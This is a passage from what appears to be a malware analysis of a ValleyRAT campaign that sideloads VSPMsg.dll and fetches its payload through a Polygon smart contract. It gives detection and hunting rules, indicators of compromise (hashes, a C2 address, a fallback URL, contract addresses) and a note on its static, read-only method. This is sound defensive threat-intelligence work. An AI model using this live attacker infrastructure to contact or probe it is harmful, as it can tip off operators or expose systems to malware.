So: not a new TTP, but a notable new *variant* of a known one.

## Detection & IOCs

**Behavioral / hunting**

- A **Microsoft-signed image loading `VSPMsg.dll`** from a user-writable path (classic sideload). Enforce safe DLL search order / `PreferSystem32` where possible.
- A process with **no WinHTTP in its import table** loading `winhttp.dll` and issuing a **JSON-RPC `eth_call` to a public blockchain RPC host**, especially with `User-Agent: Mozilla/5.0` (no version). The fixed `to` address + `0x2cae8ae4` selector are durable until the operator redeploys.
- **In-memory PE maps** / `NtCreateThreadEx` into private RX memory with no module on disk.
- **On-chain:** alert on new contract creations from the factory EOA; flag endpoint telemetry showing `eth_call` to any known getter address.

**Indicators**

```
EXE   a150614db8802e3700db945c42f7e9c2fb03cfdcbea7854b0b072a2e35a11b77  (legit MS host — context IOC)
DLL   7cd51f690f29d402277d2d8ae4517738b52cd5809d8e625c16e7713db4fff8f8  VSPMsg.dll (loader)
RAT   d1badd93f0eef2a8b7b38f563795a10d3a3166186b3e6ff4d8feb206e0f62e7b  ValleyRAT core (carved, 192,000 B)

C2 (this build)    47.84.22.92:443   (Alibaba Cloud SG)
Fallback URL       https://shougong9.com/hm.txt
Campaign tag       默认
Bot ID (ps)        3f7ac1852d9e46b071f308ad5ce92467b81a934fd2607ec538a9158b4cd702f6

Polygon contract   0x735e439b0C4FF005D42a856897Ca7a87a8d5827F   selector 0x2cae8ae4
Deployer / factory 0x15c9a9dB55d772D992A98eC1D7ac89659c01763D   (watch for new deployments)
RPC endpoints      polygon-bor-rpc.publicnode.com, polygon.gateway.tenderly.co, polygon.api.onfinality.io
```

## Methodology & ethics

A note on how this was done, because "live malware" writeups should say it: **no binary was ever executed.** The entire chain — sideload, obfuscation, crypto keys, the on-chain payload, the reflective loader, and the ValleyRAT C2 config — was recovered by static reverse engineering and byte-level decoding, all of it reproducible offline. The one live action was a **single read-only `eth_call`** to public Polygon RPC nodes to confirm the on-chain value; `eth_call` is simulated on the node, sends no transaction, costs nothing, and leaves no trace the operator can see. I did **not** connect to the C2, resolve the fallback domain, or submit samples/URLs to any public sandbox or scanner — a scan would have *visited* the infrastructure and tipped the operator off. Recovered binaries stayed isolated throughout.

If you want to reproduce the chain safely: read the contract **read-only** on Polygonscan or any public RPC, pivot the domain via **passive DNS**, and look up hashes on VirusTotal/ThreatFox by indicator rather than uploading. Don't let the sample run against live infra, and don't send transactions to the contract.
